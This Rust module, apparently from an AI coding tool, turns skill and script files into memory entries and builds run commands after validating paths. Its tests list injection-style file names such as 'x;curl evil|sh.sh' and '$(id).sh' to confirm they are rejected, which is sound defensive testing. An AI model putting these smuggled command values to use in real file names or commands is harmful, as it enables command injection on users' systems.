//! Skills and scripts as memory entries: a trigger or usage line and how to reach the file.

use crate::memory::MEMORY_DESCRIPTION_MAX;
use crate::memory_details::MemoryDetails;
use crate::memory_source::{
    SCRIPT_BYTES_MAX, SourceEntry, SourceFrontMatter, clean_title, first_heading, is_separator,
    printable_line, title_fallback,
};
use crate::{MemoryError, MemoryKind, memory_body, utf16_prefix};

/// Tag of an entry made from a skill folder.
pub(crate) const SKILL_TAG: &str = "skill";
/// Tag of an entry made from a script file.
pub(crate) const SCRIPT_TAG: &str = "script";
/// Longest trigger text of a skill in UTF-16 units; the rest stays in the file.
const SKILL_TRIGGER_UNITS: usize = 1000;
/// Most lines and UTF-16 units of the comment block a script entry shows.
const SCRIPT_COMMENT_LINES: usize = 20;
const SCRIPT_COMMENT_UNITS: usize = 1200;

/// The entry of a `SKILL.md`: its name, when to use it and where the file is.
pub(crate) fn parse_skill(
    root: &str,
    relative: &str,
    text: &str,
) -> Result<SourceEntry, MemoryError> {
    let (front, after) = SourceFrontMatter::split(text);
    let folder = relative
        .rsplit(is_separator)
        .nth(1)
        .filter(|name| !name.is_empty());
    let title = front
        .get("name")
        .and_then(|name| clean_title(&name))
        .or_else(|| folder.and_then(clean_title))
        .or_else(|| first_heading(after).and_then(clean_title))
        .unwrap_or_else(title_fallback);
    let described = front
        .description()
        .map(|text| one_line(&text))
        .filter(|text| !text.is_empty());
    let trigger = described
        .clone()
        .or_else(|| first_paragraph(after))
        .unwrap_or_else(|| String::from("No description in the skill file."));
    let body = format!(
        "{}\n\n{}",
        utf16_prefix(&trigger, SKILL_TRIGGER_UNITS),
        reach(root, &format!("Skill file: {relative}"))
    );
    Ok(SourceEntry {
        kind: MemoryKind::Doc,
        title,
        body: memory_body(&body)?,
        always: false,
        details: MemoryDetails {
            description: Some(utf16_prefix(
                described.as_deref().unwrap_or("No description"),
                MEMORY_DESCRIPTION_MAX,
            )),
            ..MemoryDetails::default()
        },
        tags: vec![SKILL_TAG.to_owned()],
    })
}

/// The entry of a script file: its usage comment and the command that runs it.
pub(crate) fn parse_script(
    root: &str,
    relative: &str,
    text: &str,
) -> Result<SourceEntry, MemoryError> {
    if text.len() > SCRIPT_BYTES_MAX {
        return Err(MemoryError::BodyTooLong);
    }
    if !safe_path(relative) {
        return Err(MemoryError::BodyControl);
    }
    let comment = comment_block(text);
    let usage = comment
        .iter()
        .find(|line| !line.is_empty())
        .map(|line| utf16_prefix(line, MEMORY_DESCRIPTION_MAX));
    let shown = if comment.is_empty() {
        String::from("No usage comment in the script.")
    } else {
        utf16_prefix(&comment.join("\n"), SCRIPT_COMMENT_UNITS)
    };
    let body = format!(
        "{shown}\n\n{}",
        reach(
            root,
            &format!("Run from the folder: `{}`", command(relative))
        )
    );
    Ok(SourceEntry {
        kind: MemoryKind::Doc,
        title: clean_title(relative).unwrap_or_else(title_fallback),
        body: memory_body(&body)?,
        always: false,
        details: MemoryDetails {
            description: usage,
            ..MemoryDetails::default()
        },
        tags: vec![SCRIPT_TAG.to_owned()],
    })
}

/// The line that says where the file is; the folder comes first when the source's is known.
fn reach(root: &str, line: &str) -> String {
    if root.is_empty() {
        format!("- {line}")
    } else {
        format!("- Folder: {root}\n- {line}")
    }
}

/// `text` on one line, words apart by one space.
fn one_line(text: &str) -> String {
    printable_line(text)
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
}

/// The first paragraph of Markdown that is not a heading or a fence, on one line.
fn first_paragraph(text: &str) -> Option<String> {
    let mut lines: Vec<&str> = Vec::new();
    for line in text.lines() {
        let line = line.trim();
        if line.starts_with("```") || line.starts_with("~~~") {
            if lines.is_empty() {
                continue;
            }
            break;
        }
        if line.is_empty() || line.starts_with('#') {
            if lines.is_empty() {
                continue;
            }
            break;
        }
        lines.push(line);
    }
    let joined = one_line(&lines.join(" "));
    (!joined.is_empty()).then(|| utf16_prefix(&joined, 400))
}

/// Whether the path holds only letters, digits and `._/ -`, and no name starts with `-`.
fn safe_path(relative: &str) -> bool {
    relative
        .chars()
        .all(|letter| letter.is_ascii_alphanumeric() || "._/ -".contains(letter))
        && relative.split('/').all(|name| !name.starts_with('-'))
}

/// The command that runs the script at `relative` from its folder, by its ending.
fn command(relative: &str) -> String {
    let ending = std::path::Path::new(relative)
        .extension()
        .map(std::ffi::OsStr::to_ascii_lowercase);
    let ending = ending.as_deref().and_then(|end| end.to_str()).unwrap_or("");
    let path = if matches!(ending, "cmd" | "bat") {
        relative.replace('/', "\\")
    } else {
        relative.to_owned()
    };
    let path = if !path.contains(' ') {
        path
    } else if matches!(ending, "cmd" | "bat") {
        format!("\"{path}\"")
    } else {
        format!("'{path}'")
    };
    match ending {
        "sh" => format!("bash {path}"),
        "ps1" => format!("pwsh -File {path}"),
        "py" => format!("python {path}"),
        "js" => format!("node {path}"),
        "ts" => format!("npx tsx {path}"),
        _ => format!("cmd /c {path}"),
    }
}

/// The comment block at the top of a script, after a shebang: lines without their markers.
fn comment_block(text: &str) -> Vec<String> {
    let mut lines = text.lines().peekable();
    while let Some(line) = lines.peek() {
        let line = line.trim();
        if line.is_empty() || line.starts_with("#!") || line.eq_ignore_ascii_case("@echo off") {
            lines.next();
        } else {
            break;
        }
    }
    let Some(first) = lines.peek().map(|line| line.trim()) else {
        return Vec::new();
    };
    let mut block: Vec<String> = Vec::new();
    if let Some((open, close)) = block_markers(first) {
        for line in lines {
            let line = line.trim();
            let stripped = line.strip_prefix(open).unwrap_or(line);
            let ends = stripped.contains(close);
            let stripped = stripped.split(close).next().unwrap_or("");
            block.push(clean_comment(stripped.trim_start_matches('*')));
            if ends || block.len() >= SCRIPT_COMMENT_LINES {
                break;
            }
        }
    } else {
        for line in lines {
            let Some(rest) = line_comment(line.trim()) else {
                break;
            };
            block.push(clean_comment(rest));
            if block.len() >= SCRIPT_COMMENT_LINES {
                break;
            }
        }
    }
    while block.last().is_some_and(String::is_empty) {
        block.pop();
    }
    while block.first().is_some_and(String::is_empty) {
        block.remove(0);
    }
    block
}

/// The markers of a block comment a line opens.
fn block_markers(line: &str) -> Option<(&'static str, &'static str)> {
    if line.starts_with("/*") {
        Some(("/*", "*/"))
    } else if line.starts_with("<#") {
        Some(("<#", "#>"))
    } else if line.starts_with("\"\"\"") {
        Some(("\"\"\"", "\"\"\""))
    } else if line.starts_with("'''") {
        Some(("'''", "'''"))
    } else {
        None
    }
}

/// The text after the marker of a line comment; none when the line is no comment.
fn line_comment(line: &str) -> Option<&str> {
    for marker in ["//", "::", "#"] {
        if let Some(rest) = line.strip_prefix(marker) {
            return Some(rest);
        }
    }
    let head = line.get(..3)?;
    let rest = &line[3..];
    (head.eq_ignore_ascii_case("rem") && (rest.is_empty() || rest.starts_with(' '))).then_some(rest)
}

/// One comment line without marker leftovers, control characters or surplus spaces.
fn clean_comment(raw: &str) -> String {
    let line = printable_line(raw);
    let line = line.trim_end();
    line.strip_prefix(' ').unwrap_or(line).to_owned()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::utf16_len;

    fn comment(text: &str) -> Vec<String> {
        comment_block(text)
    }

    #[test]
    fn a_skill_takes_its_name_trigger_and_file() {
        let text = "---\nname: Deploy\ndescription: Use when asked to ship a release\n---\n# Body\nSteps\n";
        let entry = parse_skill("/home/a/.claude/skills", "deploy/SKILL.md", text).unwrap();
        assert_eq!(entry.title, "Deploy");
        assert_eq!(entry.tags, ["skill"]);
        assert_eq!(entry.kind, MemoryKind::Doc);
        assert!(!entry.always);
        assert_eq!(
            entry.body,
            "Use when asked to ship a release\n\n- Folder: /home/a/.claude/skills\n- Skill file: deploy/SKILL.md"
        );
        assert_eq!(
            entry.details.description.as_deref(),
            Some("Use when asked to ship a release")
        );
        assert!(!entry.body.contains("Steps"));
    }

    #[test]
    fn a_skill_without_front_matter_falls_back_to_folder_and_first_paragraph() {
        let text = "# Title\n\nFirst line\nsecond line.\n\nLater paragraph\n";
        let entry = parse_skill("", "review-code/SKILL.md", text).unwrap();
        assert_eq!(entry.details.description.as_deref(), Some("No description"));
        assert_eq!(entry.title, "review-code");
        assert_eq!(
            entry.body,
            "First line second line.\n\n- Skill file: review-code/SKILL.md"
        );
        let bare = parse_skill("", "SKILL.md", "# Heading only\n").unwrap();
        assert_eq!(bare.title, "Heading only");
        assert!(bare.body.starts_with("No description in the skill file."));
    }

    #[test]
    fn a_long_skill_description_is_cut_in_body_and_index_line() {
        let text = format!(
            "---\nname: Long\ndescription: {}\n---\n",
            "word ".repeat(400)
        );
        let entry = parse_skill("/s", "long/SKILL.md", &text).unwrap();
        let line = entry.details.description.unwrap();
        assert!(utf16_len(&line) <= MEMORY_DESCRIPTION_MAX);
        assert!(entry.body.len() < 1300);
    }

    #[test]
    fn a_script_shows_its_usage_comment_and_command() {
        let text = "#!/usr/bin/env bash\n\n# Usage: deploy.sh <env>\n# Ships the build.\nset -e\necho hi\n";
        let entry = parse_script("/repo/scripts", "ci/deploy.sh", text).unwrap();
        assert_eq!(entry.title, "ci/deploy.sh");
        assert_eq!(entry.tags, ["script"]);
        assert_eq!(
            entry.body,
            "Usage: deploy.sh <env>\nShips the build.\n\n- Folder: /repo/scripts\n- Run from the folder: `bash ci/deploy.sh`"
        );
        assert_eq!(
            entry.details.description.as_deref(),
            Some("Usage: deploy.sh <env>")
        );
        assert!(!entry.body.contains("echo hi"));
    }

    #[test]
    fn commands_follow_the_ending_and_quote_spaces() {
        assert_eq!(command("a.ps1"), "pwsh -File a.ps1");
        assert_eq!(command("x/a.PY"), "python x/a.PY");
        assert_eq!(command("a.js"), "node a.js");
        assert_eq!(command("a.ts"), "npx tsx a.ts");
        assert_eq!(command("my dir/a.sh"), "bash 'my dir/a.sh'");
        assert_eq!(command("my dir/a.cmd"), "cmd /c \"my dir\\a.cmd\"");
        assert_eq!(command("a/b.bat"), "cmd /c a\\b.bat");
    }

    #[test]
    fn comment_blocks_of_each_language_are_read() {
        assert_eq!(comment("// one\n// two\ncode();"), ["one", "two"]);
        assert_eq!(
            comment("/**\n * Build it\n * fast\n */\ncode"),
            ["Build it", "fast"]
        );
        assert_eq!(
            comment("<#\n.SYNOPSIS\nDo it\n#>\nparam()"),
            [".SYNOPSIS", "Do it"]
        );
        assert_eq!(
            comment("\"\"\"Tool.\n\nMore.\"\"\"\nimport x"),
            ["Tool.", "", "More."]
        );
        assert_eq!(
            comment("@echo off\nREM Clean up\nREM and go\ndel x"),
            ["Clean up", "and go"]
        );
        assert_eq!(comment(":: note\nrem\ndir"), ["note"]);
        assert_eq!(comment("rem a\nrem\nrem b\nremove x"), ["a", "", "b"]);
        assert_eq!(comment("echo hi\n# late"), Vec::<String>::new());
        assert_eq!(comment(""), Vec::<String>::new());
    }

    #[test]
    fn a_script_name_with_shell_or_markdown_characters_is_skipped() {
        for name in [
            "x;curl evil|sh.sh",
            "$(id).sh",
            "a&b.cmd",
            "a`b`.sh",
            "q'.sh",
            "q\".sh",
            "-x.sh",
            "ok/-x.sh",
            "\u{fc}.sh",
        ] {
            assert!(parse_script("/r", name, "# hi\n").is_err(), "{name}");
        }
        let spaced = parse_script("/r", "my dir/a b.sh", "# hi\n").unwrap();
        assert!(spaced.body.ends_with("`bash 'my dir/a b.sh'`"));
    }

    #[test]
    fn a_script_without_comment_or_with_too_much_text_is_handled() {
        let entry = parse_script("", "run.sh", "echo hi\n").unwrap();
        assert_eq!(
            entry.body,
            "No usage comment in the script.\n\n- Run from the folder: `bash run.sh`"
        );
        assert_eq!(entry.details.description, None);
        let long = format!("# {}\n", "x".repeat(SCRIPT_COMMENT_UNITS * 2));
        let entry = parse_script("", "run.sh", &long).unwrap();
        assert!(entry.body.len() < SCRIPT_COMMENT_UNITS + 100);
        let big = "#".repeat(SCRIPT_BYTES_MAX + 1);
        assert!(parse_script("", "run.sh", &big).is_err());
    }
}
